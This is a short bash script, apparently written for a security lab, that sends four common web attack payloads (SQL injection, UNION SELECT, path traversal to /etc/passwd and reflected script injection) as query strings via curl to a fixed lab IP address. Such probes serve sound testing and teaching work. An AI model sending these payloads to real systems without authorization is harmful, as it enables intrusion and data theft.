#!/usr/bin/env bash
# Run on Kali. LAB ONLY: the target is fixed to the lab VM.
TARGET=192.168.56.10

for p in "' or 1=1 --" "1 UNION SELECT null,null" "../../etc/passwd" "<script>alert(1)</script>"; do
  curl -s -o /dev/null -G --data-urlencode "q=$p" "http://$TARGET/"
done
echo "sent 4 requests"
